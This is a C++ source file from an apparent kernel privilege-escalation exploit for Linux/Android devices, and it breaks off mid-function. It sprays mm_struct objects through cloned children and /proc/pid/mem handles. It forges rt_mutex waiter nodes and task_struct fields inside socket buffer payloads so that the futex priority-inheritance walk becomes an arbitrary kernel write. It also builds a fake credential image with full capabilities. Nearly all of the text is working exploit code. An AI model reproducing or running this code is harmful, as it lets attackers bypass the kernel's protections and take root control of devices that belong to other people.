#include "common.h"
#include <cstdarg>
#include "kernel/runtime_struct_offsets.h"
#include "support/trial_log.hpp"

#include <array>
#include <string_view>
#include <sys/stat.h>
#include <sys/syscall.h>
#include "route/route_policy.hpp"
#include "race/pregate.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"
#include "kernel/target.h"
#include "kernelsnitch/kernelsnitch.h"

#if defined(__ANDROID__)
#include <android/log.h>
#endif

/* Session aliases kept from the preprocessor era: the attack statements were
 * written with these short names, and references preserve every call site
 * without the macro. */
namespace {
    auto &ks = ghostlock::session::g_exploit_session.heap.snitch;
    auto &mm_objs_per_slab = ghostlock::session::g_exploit_session.heap.mm_objs_per_slab;
    auto &reclaim_sv = ghostlock::session::g_exploit_session.heap.current.reclaim.fd;
    auto &prepare_ctx = ghostlock::session::g_exploit_session.heap.prepare;
    auto &spray_ctx = ghostlock::session::g_exploit_session.heap.spray;
    auto &pre_ctx = ghostlock::session::g_exploit_session.heap.pre;
    auto &post_ctx = ghostlock::session::g_exploit_session.heap.post;
    auto &child_leak = ghostlock::session::g_exploit_session.heap.leak_child;

    /* The skb buffer is reallocated on every prepare pass, so the pointer is
     * read at each use instead of being bound once. */
    unsigned char *skb_buf() {
        return ghostlock::session::g_exploit_session.heap.skb_buffer.get();
    }
} // namespace

namespace ghostlock::support {
    static const profile::kernel_offsets *profile_values(void) {
        return session::g_exploit_session.profile.values();
    }

    static long long ms_since(const struct timespec *t0) {
        return static_cast<long long>(runtime_time::runtime_elapsed_ms(t0));
    }

    /* Persist stage-boundary diagnostics before a kernel panic or filesystem
     * rollback can discard buffered lines. Unsupported fsync targets are ignored. */
    void log_sync(void) {
        fflush(stdout);
        (void) fsync(STDOUT_FILENO);
    }

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept {
        trial_stage("exit_fail_stop");
        pr_error("terminal dirty race: %s errno=%d; stopping native process\n",
                 reason ? reason : "unknown", error_number);
        log_sync();
        syscall(SYS_exit_group, 70);
        __builtin_unreachable();
    }

    void read_first_line(const char *path, char *buf, size_t len) {
        if (!len) {
            return;
        }
        snprintf(buf, len, "unreadable");
        support::UniqueFd fd(open(path, O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            return;
        }
        const ssize_t n = read(fd.get(), buf, len - 1);
        const int32_t saved_errno = errno;
        fd.reset();
        if (n <= 0) {
            errno = saved_errno;
            snprintf(buf, len, "unreadable");
            return;
        }
        buf[n] = 0;
        buf[strcspn(buf, "\r\n")] = 0;
    }

    void log_startup_context(void) {
        std::array < char, 256 > attr{};
        std::array < char, 32 > enforce{};
        std::array < char, 4096 > status{};
        std::array < char, 160 > limits{};
        snprintf(limits.data(), limits.size(),
                 "NoNewPrivs=? Seccomp=? Seccomp_filters=?");
        read_first_line("/proc/self/attr/current", attr.data(), attr.size());
        read_first_line("/sys/fs/selinux/enforce", enforce.data(), enforce.size());
        support::UniqueFd fd(open("/proc/self/status", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), status.data(), status.size() - 1);
            if (n > 0) {
                status[static_cast<size_t>(n)] = 0;
                const std::array<const char *, 3> names = {
                    "NoNewPrivs:", "Seccomp:", "Seccomp_filters:"
                };
                std::array < std::array < char, 32 >, 3 > values = {
                    {
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                    }
                };
                const std::string_view status_view(status.data(), static_cast<size_t>(n));
                for (size_t i = 0; i < names.size(); i++) {
                    const size_t at = status_view.find(names[i]);
                    if (at == std::string_view::npos) continue;
                    std::string_view rest =
                            status_view.substr(at + strlen(names[i]));
                    const size_t first = rest.find_first_not_of("\t ");
                    if (first == std::string_view::npos) {
                        values[i][0] = 0;
                        continue;
                    }
                    rest.remove_prefix(first);
                    size_t len = rest.find_first_of("\r\n");
                    if (len == std::string_view::npos) len = rest.size();
                    if (len >= values[i].size()) {
                        len = values[i].size() - 1;
                    }
                    memcpy(values[i].data(), rest.data(), len);
                    values[i][len] = 0;
                }
                snprintf(limits.data(), limits.size(), "NoNewPrivs=%s Seccomp=%s "
                         "Seccomp_filters=%s", values[0].data(), values[1].data(),
                         values[2].data());
            }
        }
        struct timespec boot;
        SYSCHK(clock_gettime(CLOCK_BOOTTIME, &boot));
        double boot_ms =
                static_cast<double>(boot.tv_sec) * 1000.0 + static_cast<double>(boot.tv_nsec) / 1e6;
        pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u "
                   "boot_ms=%.0f attr=%s enforce=%s\n",
                   getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms,
                   attr.data(), enforce.data());
        pr_success("startup limits pid=%d %s\n", getpid(), limits.data());
        pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
                   getpid(), kernel::BUILD_VARIANT_LABEL);
        pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
                   "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
                   "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
                   getpid(), (unsigned long long) session::g_exploit_session.addresses.phys_offset,
                   (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                   (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                         session::g_exploit_session.addresses.phys_offset),
                   (unsigned long long) ghostlock::profile::slide_nfulnl_logger(),
                   (unsigned long long) ghostlock::profile::slide_random_boot_id_data(),
                   (unsigned long long) ghostlock::profile::slide_init_task(),
                   (unsigned long long) ghostlock::profile::slide_root_task_group(),
                   (unsigned long long) ghostlock::profile::slide_sysctl_bootid());
    }

    void disable_rseq_for_thread(void) {
        return;
    }

    namespace {
        /* pass6.3 R2: shared enter/post tag so reconstruction is mechanical. */
        const char *futex_cmd_tag(int32_t cmd) noexcept {
            switch (cmd) {
                case FUTEX_LOCK_PI: return "futex_lock_pi";
                case FUTEX_UNLOCK_PI: return "futex_unlock_pi";
                case FUTEX_CMP_REQUEUE_PI: return "futex_cmp_requeue_pi";
                default: return "futex_other";
            }
        }
    } // namespace

    long futex_op(uint32_t *uaddr, int32_t op, uint32_t val,
                  const void *timeout_or_value, uint32_t *uaddr2,
                  uint32_t val3) {
        /* pass6.2 per-syscall audit (owner addendum): entry/exit lines with
         * args, ret, errno and the trial-log timestamp, durable before the
         * call and after the return. Audited: the PI ops on the route path
         * (LOCK_PI / UNLOCK_PI / CMP_REQUEUE_PI). The WAIT_REQUEUE_PI park is
         * deliberately NOT audited here: an O_SYNC write between
         * waiter_waiting.store(1) and the futex entry would shift the requeue
         * race window. errno is preserved around both lines so caller-visible
         * semantics are byte-identical. pass6.3 R2: enter and post share the
         * tag= key and the post line is the uniform SYSPOST form. */
        const int32_t cmd = op & FUTEX_CMD_MASK;
        const bool audit = cmd == FUTEX_LOCK_PI || cmd == FUTEX_UNLOCK_PI ||
                           cmd == FUTEX_CMP_REQUEUE_PI;
        const char *tag = futex_cmd_tag(cmd);
        if (audit) {
            const int saved = errno;
            pr_info("FUTEXOP enter tag=%s cmd=%d uaddr=%p val=%u uaddr2=%p "
                    "val3=%u t=%lldus\n",
                    tag, cmd, static_cast<void *>(uaddr), val,
                    static_cast<void *>(uaddr2), val3, trial_now_us());
            errno = saved;
        }
        const long ret =
                syscall(SYS_futex, uaddr, op, val, timeout_or_value, uaddr2, val3);
        if (audit) {
            const int saved = errno;
            pr_info("SYSPOST tag=%s ret=%ld errno=%d word=%u t=%lldus\n", tag,
                    ret, saved, uaddr != nullptr ? *uaddr : 0u, trial_now_us());
            errno = saved;
        }
        return ret;
    }

    long sched_setattr_raw(int32_t tid, int32_t nice_value) {
        kernel::local_sched_attr attr;
        memset(&attr, 0, sizeof(attr));
        attr.size = sizeof(attr);
        attr.sched_policy = 3; /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
        attr.sched_nice = nice_value;
        errno = 0;
        return syscall(274, tid, &attr, 0);
    }

    long sched_setattr_tid(int32_t tid, int32_t nice_value) {
        long ret = sched_setattr_raw(tid, nice_value);
        /* pass6.4 R2: uniform post-call audit (the enter banner is the
         * consumer's trigger_diag, tag=sched_setattr). errno preserved. */
        {
            const int saved = errno;
            pr_info("SYSPOST tag=sched_setattr ret=%ld errno=%d t=%lldus\n",
                    ret, saved, trial_now_us());
            errno = saved;
        }
        if (ret != 0) {
            pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
        }
        return ret;
    }

    void init_p0_profile(void) {
        pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
                (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                      session::g_exploit_session.addresses.phys_offset));
    }

    void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    static int32_t fill_profile_cred_copy(unsigned char *p, size_t off) {
        const profile::kernel_offsets *v = profile_values();
        if (!v || !v->credential.copy_size || v->credential.copy_size > kernel::ORDER3_SIZE ||
            v->credential.usage_offset + sizeof(uint32_t) > v->credential.copy_size ||
            v->credential.caps_offset + v->credential.caps_count * sizeof(uint64_t) >
            v->credential.copy_size) {
            pr_error("credential copy profile is incomplete\n");
            return 0;
        }
        unsigned char *c = p + off;
        memset(c, 0, v->credential.copy_size);
        put32(c, v->credential.usage_offset, v->credential.usage_value);
        for (uint32_t i = 0; i < v->credential.caps_count; i++) {
            put64(c, v->credential.caps_offset + i * sizeof(uint64_t), v->credential.caps_value);
        }

        const std::array<uint32_t, 4> ref_offsets = {
            v->credential.ref0_offset, v->credential.ref1_offset,
            v->credential.ref2_offset, v->credential.ref3_offset,
        };
        const std::array<uint64_t, 4> ref_images = {
            v->credential.ref0_image, v->credential.ref1_image,
            v->credential.ref2_image, v->credential.ref3_image,
        };
        if (v->credential.ref_count > ref_offsets.size()) {
            pr_error("credential reference count %u exceeds the %zu slots\n",
                     v->credential.ref_count, ref_offsets.size());
            return 0;
        }
        for (size_t i = 0; i < v->credential.ref_count; i++) {
            if (ref_offsets[i] + sizeof(uint64_t) > v->credential.copy_size) {
                pr_error("credential reference %zu exceeds configured copy size\n", i);
                return 0;
            }
            put64(c, ref_offsets[i],
                  session::g_exploit_session.addresses.data_alias(ref_images[i]));
        }

        /* pass12 (PR#960 fix 5): device-specific tail word. It must be an
         * explicit profile value: the old hardcoded 0xa8/2 write could
         * overwrite another configured field and its eight-byte store went
         * past copy_size for sizes 169..175. Absent => not provided =>
         * skipped (our 5.10 marble profiles carry no tail today: their
         * copy_size leaves no room for an eight-byte word at 0xa8). */
        const bool has_tail_offset = v->credential.tail_offset.has_value();
        const bool has_tail_value = v->credential.tail_value.has_value();
        if (has_tail_offset != has_tail_value) {
            pr_error("credential tail requires both tail_offset and tail_value\n");
            return 0;
        }
        if (has_tail_offset) {
            const uint64_t tail_offset = *v->credential.tail_offset;
            if (tail_offset > v->credential.copy_size ||
                sizeof(uint64_t) >
                    static_cast<uint64_t>(v->credential.copy_size) - tail_offset) {
                pr_error("credential tail exceeds configured copy size\n");
                return 0;
            }
            const uint64_t tail_end = tail_offset + sizeof(uint64_t);
            const auto overlaps = [tail_offset, tail_end](uint64_t offset,
                                                          uint64_t length) {
                return offset < tail_end && tail_offset < offset + length;
            };
            if (overlaps(v->credential.usage_offset, sizeof(uint32_t)) ||
                overlaps(v->credential.caps_offset,
                         static_cast<uint64_t>(v->credential.caps_count) *
                             sizeof(uint64_t))) {
                pr_error("credential tail overlaps usage or capabilities\n");
                return 0;
            }
            for (size_t i = 0; i < v->credential.ref_count; i++) {
                if (overlaps(ref_offsets[i], sizeof(uint64_t))) {
                    pr_error("credential tail overlaps reference %zu\n", i);
                    return 0;
                }
            }
            put64(c, static_cast<size_t>(tail_offset),
                  *v->credential.tail_value);
        }
        return 1;
    }

    pid_t clone_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) {
                _exit(0);
            }
            (void) kernel::pin_to_core(
                static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            for (;;) {
                pause();
            }
        }
        return child;
    }

    pid_t clone_leak_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            ghostlock::kernelsnitch::context_find_collisions(ks);
            exit(0);
        }
        return child;
    }

    int32_t open_memfd(pid_t child) {
        std::array < char, 64 > path{};
        snprintf(path.data(), path.size(), "/proc/%d/mem", child);
        return SYSCHK(open(path.data(), O_RDONLY));
    }

    void kill_child(pid_t child) {
        if (child <= 0) {
            return;
        }
        SYSCHK(kill(child, SIGKILL));
        SYSCHK(waitpid(child, nullptr, 0));
    }

    void close_reclaim_sockets(void) {
        session::g_exploit_session.heap.current.destroy();
    }

    int32_t quarantine_reclaim_sockets(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.quarantine,
                                                               memory::PayloadPageState::Quarantined);
    }

    void release_quarantined_reclaim_sockets(void) {
        session::g_exploit_session.heap.quarantine.destroy();
    }

    Status stash_prebuilt_page(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.prebuilt,
                                                               memory::PayloadPageState::Prebuilt);
    }

    Status activate_prebuilt_page(void) {
        if (!session::g_exploit_session.heap.prebuilt.has_reclaim()) return false;
        close_reclaim_sockets();
        return session::g_exploit_session.heap.prebuilt.move_to(session::g_exploit_session.heap.current,
                                                                memory::PayloadPageState::Current);
    }

    void discard_prebuilt_page(void) {
        session::g_exploit_session.heap.prebuilt.destroy();
    }

    void cleanup_page_prepare_state(void) {
        memory::close_ctx_memfds(&prepare_ctx);
        memory::close_ctx_memfds(&spray_ctx);
        memory::close_ctx_memfds(&pre_ctx);
        memory::close_ctx_memfds(&post_ctx);
        if (session::g_exploit_session.heap.leak_memfd.get() > 0) {
            session::g_exploit_session.heap.leak_memfd.reset();
        }
        memory::free_ctx_storage(&prepare_ctx);
        memory::free_ctx_storage(&spray_ctx);
        memory::free_ctx_storage(&pre_ctx);
        memory::free_ctx_storage(&post_ctx);
        session::g_exploit_session.heap.skb_buffer.reset();
    }

    int32_t clone_memfd(void) {
        pid_t child = clone_child();
        int32_t fd = open_memfd(child);
        kill_child(child);
        return fd;
    }

    void prepare_ctxs(void) {
        prepare_ctx.childs.assign(8 * mm_objs_per_slab, 0);
        prepare_ctx.memfds.assign(8 * mm_objs_per_slab, 0);

        spray_ctx.childs.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);
        spray_ctx.memfds.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);

        pre_ctx.childs.assign(mm_objs_per_slab - 1, 0);
        pre_ctx.memfds.assign(mm_objs_per_slab - 1, 0);

        post_ctx.childs.assign(mm_objs_per_slab, 0);
        post_ctx.memfds.assign(mm_objs_per_slab, 0);
    }

    int32_t prepare_skb_payload(uintptr_t base, const memory::WriteRequest *request) {
        memset(skb_buf(), 0, kernel::SKB_SEND_SIZE);

        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        long long payload_delta = tcp_layout ? 0 : kernel::SKB_DATA_DELTA;
        /* 5.10 socketpair skbs copy the stream at page-offset 0, so the
         * fake-lock zeros must sit at page-offset LOCK_OFF: bias 0 puts the
         * LOCK_OFF stamp at chunk+0xe80 = fake_lock. The 6.1-tuned 0xe80 bias
         * shifted every stamp by 0x1d00, leaving fake_lock pointing at an
         * unstamped (nonzero) mm-template field - the walk's trylock then
         * spins forever on garbage and the watchdog reboots. */
        size_t chunk_bias = tcp_layout ? 0 : static_cast<size_t>(kernel::SKB_FRAG_BIAS);
        size_t fake_task_off = tcp_layout ? kernel::TCP_FAKE_TASK_OFF : static_cast<size_t>(kernel::FAKE_TASK_OFF);

        uintptr_t payload_base = base + static_cast<uintptr_t>(payload_delta);

        (session::g_exploit_session.heap.current.fake_lock) = payload_base + kernel::LOCK_OFF;
        (session::g_exploit_session.heap.current.fake_w0) = payload_base + kernel::W0_OFF;
        (session::g_exploit_session.heap.current.fake_task) = payload_base + fake_task_off;
        uintptr_t default_fops = payload_base + kernel::FOPS_TABLE_OFF;
        uintptr_t credential_fops =
                payload_base + (tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF);
        memory::PayloadWriteLayout write_layout = payload_write_layout(
            request, base, default_fops, credential_fops,
            session::g_exploit_session.addresses.
            data_alias(session::g_exploit_session.addresses.init_cred_image_addr()));
        (session::g_exploit_session.heap.current.fake_parent) = write_layout.parent;
        (session::g_exploit_session.heap.current.fake_right) = write_layout.right;
        (session::g_exploit_session.heap.current.fake_left) = write_layout.left;
        (session::g_exploit_session.heap.current.fake_fops) = write_layout.fops;

        uintptr_t write_pc = (session::g_exploit_session.heap.current.fake_parent);
        uintptr_t write_right = (session::g_exploit_session.heap.current.fake_right);
        uintptr_t write_left = (session::g_exploit_session.heap.current.fake_left);
        /* Direct-map aliases (data_addr) resolve to the same physical pages and are
         * dereferenceable on every SoC — the tcp route already uses ghostlock::profile::slide_init_task()
         * the same way for the on-stack waiter (upstream U01-D). */
        uint64_t waiter_task = ghostlock::profile::slide_init_task();
        uint64_t task_group = ghostlock::profile::slide_root_task_group();
        uint64_t pi_top_task = ghostlock::profile::slide_init_task();

        const profile::kernel_offsets *v = profile_values();
        int32_t compact = session::g_exploit_session.profile.has_compact_waiter();

        for (size_t chunk = 0; chunk < kernel::SKB_SEND_SIZE; chunk += kernel::ORDER3_SIZE) {
            unsigned char *p = skb_buf() + chunk + chunk_bias;

            /* pass6.6 (DIAGNOSIS11 §3): canary-fill every unowned 8-byte
             * word of the chunk FIRST - the stamps and the pass6.5 plant
             * below write afterwards and win over any overlap, so the
             * byte-untouched routes keep their exact bytes. */
            memory::fill_plant_canaries(
                    {reinterpret_cast<std::byte *>(p), kernel::ORDER3_SIZE},
                    payload_delta);
            /* pass6.5 (DIAGNOSIS10 §3): walk-safe fake rt_mutex plant. The
             * PI walk dequeues through a fake lock whose header must be a
             * coherent rt_mutex: wait_lock=0 (qspinlock unlocked), a
             * single-node waiters tree whose root/leftmost = the planted node,
             * owner=NULL (the walk takes the verified [9] clean exit right
             * after the requeue, instead of hopping onto a task whose
             * unstamped thread_info kills task_rq_lock). The legacy page-base
             * lock (fake_lock: multicast/TCP/legacy consumers) points at the
             * W0 waiter below (its +0x38 already equals fake_lock, satisfying
             * rt_mutex_top_waiter's BUG_ON(w->lock == lock)). Each pass6.1
             * lock slot gets its OWN header + node - the slot rotates per
             * attempt and BUG_ON forbids a shared node. */
            {
                const memory::RtMutexHeaderSpec legacy_header{
                        static_cast<uintptr_t>(session::g_exploit_session
                                                        .heap.current.fake_w0),
                        0};
                (void) memory::build_rt_mutex_header(
                        {reinterpret_cast<std::byte *>(p + kernel::LOCK_OFF),
                         memory::kRtMutexHeaderBytes},
                        legacy_header);
            }
            for (uint32_t slot = 0; slot < attack::kSprayLockSlotRotation;
                 slot++) {
                /* pass7.4 (DIAGNOSIS19 §4): one geometry authority per slot -
                 * the header rb_root stamp and the node plant target both come
                 * from attack::slot_geometry, so they cannot diverge. */
                const attack::SlotGeometry geo =
                        attack::slot_geometry(base, slot);
                const uintptr_t slot_va = geo.slot_va;
                const uintptr_t node_va = geo.node_va;
                const uintptr_t slot_off = slot_va - base;
                const uintptr_t node_off = node_va - base;
                /* buffer offset that lands at kernel chunk offset K is
                 * K - payload_delta (the LOCK_OFF stamp at buffer 0xe80 maps
                 * to kernel 0x000 in the select layout and 0xe80 in TCP). */
                const auto plant_at = [p, payload_delta](uintptr_t off) {
                    return p + static_cast<size_t>(
                                   static_cast<long long>(off) - payload_delta);
                };
                unsigned char *slot_p = plant_at(slot_off);
                unsigned char *node_p = plant_at(node_off);
                const memory::RtMutexHeaderSpec header{node_va, 0};
                const memory::RtMutexWaiterSpec node{
                        node_va, slot_va,
                        static_cast<uintptr_t>(waiter_task),
                        memory::kRtMutexSentinelPrio};
                (void) memory::build_rt_mutex_header(
                        {reinterpret_cast<std::byte *>(slot_p),
                         memory::kRtMutexHeaderBytes},
                        header);
                (void) memory::build_rt_mutex_waiter_node(
                        {reinterpret_cast<std::byte *>(node_p),
                         memory::kRtMutexWaiterNodeBytes},
                        node);
            }

            if (compact) {
                /* Words ride the erase relink: pc = value, rb_left = dest,
                 * rb_right = 0 or the one-child arm also clobbers *(value) with
                 * dest-8. Value 0 uses pc = dest-8 (stores 0 at *dest); pc = 0
                 * would leave the node parentless for enqueue_pi to trash
                 * fake_task. prio > 120 gates this erase. The relink's second
                 * write lands in *(value+8): cred image on W2, page rb_root at 0. */
                put64(p, kernel::W0_OFF + 0x00, 1); /* tree_entry.rb_parent_color */
                put64(p, kernel::W0_OFF + 0x08, 0); /* tree_entry.rb_right */
                put64(p, kernel::W0_OFF + 0x10, 0); /* tree_entry.rb_left */
                (void) encode_compact_waiter(
                    {
                        reinterpret_cast<std::byte *>(p + kernel::W0_OFF),
                        memory::kCompactWaiterBytes
                    },
                    *request, write_layout);
                put64(p, kernel::W0_OFF + 0x30, waiter_task); /* task */
                put64(p, kernel::W0_OFF + 0x38, (session::g_exploit_session.heap.current.fake_lock)); /* lock */
                /* A flat 5.10 waiter puts prio at 0x40. Writing it at 0x44
                 * leaves prio at 0 and fails the erase's prio > 120 gate. */
                const uint32_t prio_off = session::g_exploit_session.profile
                                                  .waiter_prio_offset(
                                                          kernel::FAKE_WAITER_PRIO_OFF_SPLIT);
                if (prio_off == kernel::FAKE_WAITER_PRIO_OFF_SPLIT) {
                    put32(p, kernel::W0_OFF + 0x40, 0); /* wake_state */
                }
                put32(p, kernel::W0_OFF + prio_off, kernel::FAKE_WAITER_PRIO); /* prio */
                put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                put64(p, kernel::W0_OFF + 0x50, 0); /* ww_ctx */
            } else {
                /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
                put64(p, kernel::W0_OFF + 0x00, 1);
                put64(p, kernel::W0_OFF + 0x08, 0);
                put64(p, kernel::W0_OFF + 0x10, 0);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TASK_OFF, waiter_task);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_LOCK_OFF,
                      (session::g_exploit_session.heap.current.fake_lock));
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_WAKE_STATE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_WW_CTX_OFF, 0);
            }

            /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
            uint32_t ft_prio_off = compact
                                       ? v->task.prio
                                       : ghostlock::profile::fake_task_prio_off();
            uint32_t ft_nprio_off = compact
                                        ? v->task.normal_prio
                                        : ghostlock::profile::fake_task_normal_prio_off();
            uint32_t ft_tg_off = compact
                                     ? v->task.sched_task_group
                                     : ghostlock::profile::fake_task_task_group_off();
            uint32_t ft_pi_lock_off = compact
                                          ? v->task.pi_lock
                                          : ghostlock::profile::fake_task_pi_lock_off();
            uint32_t ft_pi_wait_off = compact
                                          ? v->task.pi_waiters
                                          : ghostlock::profile::fake_task_pi_waiters_off();
            uint32_t ft_pi_top_off = compact
                                         ? v->task.pi_top_task
                                         : ghostlock::profile::fake_task_pi_top_task_off();
            uint32_t ft_pi_blocked_off = compact
                                             ? v->task.pi_blocked_on
                                             : ghostlock::profile::fake_task_pi_blocked_on_off();

            put32(p, fake_task_off + kernel::FAKE_TASK_USAGE_OFF, 0x100);
            put32(p, fake_task_off + ft_prio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_nprio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_pi_lock_off, 0);
            /* Empty PI waiters avoid tree rebalancing during reinsertion. */
            put64(p, fake_task_off + ft_pi_wait_off, 0);
            put64(p, fake_task_off + ft_pi_wait_off + 0x08, 0);
            put64(p, fake_task_off + ft_tg_off, task_group);
            put64(p, fake_task_off + ft_pi_top_off, pi_top_task);
            put64(p, fake_task_off + ft_pi_blocked_off, 0);

            put64(p, kernel::RIGHT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::RIGHT_OFF + 0x08, 0);
            put64(p, kernel::RIGHT_OFF + 0x10, 0);

            put64(p, kernel::LEFT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::LEFT_OFF + 0x08, 0);
            put64(p, kernel::LEFT_OFF + 0x10, 0);

            if (write_layout.needs_credential_copy &&
                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {
                return 0;
            }
        }
        return 1;
    }

    /* TODO(CPP07-OWNER): partial prepare failure injection still needs a
     * syscall-level fault-injection framework; the ownership refactor itself is
     * complete (CPP12h). Completion: add the framework, cover the early-exit
     * paths, then delete this comment and the residual row. */
    uintptr_t prepare_kernel_page(const memory::WriteRequest *request) {
        trial_stage("spray_begin");
        struct timespec t_spray;
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        /* Release every userspace reference from the preceding write before the
         * context arrays are replaced. Keeping the final post-spray memfd pinned
         * leaked one mm_struct per stage and progressively poisoned later sprays. */
        close_reclaim_sockets();
        cleanup_page_prepare_state();
        mm_objs_per_slab = kernel::ORDER3_SIZE /
                           session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ);
        prepare_ctxs();

        session::g_exploit_session.heap.skb_buffer = std::make_unique<unsigned char[]>(kernel::SKB_SEND_SIZE);
        memset(skb_buf(), 0x41, kernel::SKB_SEND_SIZE);

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            prepare_ctx.childs[i] = clone_child();
            prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
        }

        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            spray_ctx.childs[i] = clone_child();
            spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
        }

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        kernelsnitch::KernelSnitchOwner snitch = kernelsnitch::KernelSnitchOwner::create(
            session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ),
            kernel::MM_ORDER, static_cast<size_t>(cpu_count), ghostlock::profile::kernelsnitch_collisions(), 0,
            static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        /* The forked leak child borrows the shared mmap context through this
         * compatibility alias; the owner remains the only releaser. */
        auto clear_snitch_alias =
                make_scope_exit([]() noexcept { ks = nullptr; });
        /* pass6.4 R2: the kernelsnitch setup does the futex-hash mmap and
         * probe-table setup internally (upstream code, untouched) - audited
         * at call-site granularity so no phase boundary is invisible. */
        pr_info("SYSCALL enter tag=snitch_setup t=%lldus\n", trial_now_us());
        ks = snitch.get();
        pr_info("SYSPOST tag=snitch_setup ret=%d errno=%d t=%lldus\n",
                ks != nullptr ? 1 : 0, errno, trial_now_us());
        pr_info("[spray] mm spray + kernelsnitch ready (cpu=%d) +%lldms\n",
                cpu_count, ms_since(&t_spray));
        trial_stage("SPRAY:mmspray_ready");

        /* pass6.4 R2: every spray sub-step is bracketed by durable banners
         * (counts in the closing line; per-iteration lines would perturb the
         * very slab spray they observe - see DIAGNOSIS9 §line-order). */
        trial_stage("SPRAY:clones_begin");
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.childs[i] = clone_child();
        }
        child_leak = ChildProcess(clone_leak_child());
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.childs[i] = clone_child();
        }
        pr_info("SPRAY:clones_end pre=%zu leak=1 post=%zu t=%lldus\n",
                pre_ctx.childs.size(), post_ctx.childs.size(), trial_now_us());

        trial_stage("SPRAY:memfds_begin");
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
        }
        session::g_exploit_session.heap.leak_memfd.reset(open_memfd(child_leak.get()));
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
        }
        pr_info("SPRAY:memfds_end pre=%zu leak=1 post=%zu t=%lldus\n",
                pre_ctx.childs.size(), post_ctx.childs.size(), trial_now_us());

        trial_stage("SPRAY:reap_begin");
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            kill_child(pre_ctx.childs[i]);
        }
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            kill_child(post_ctx.childs[i]);
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
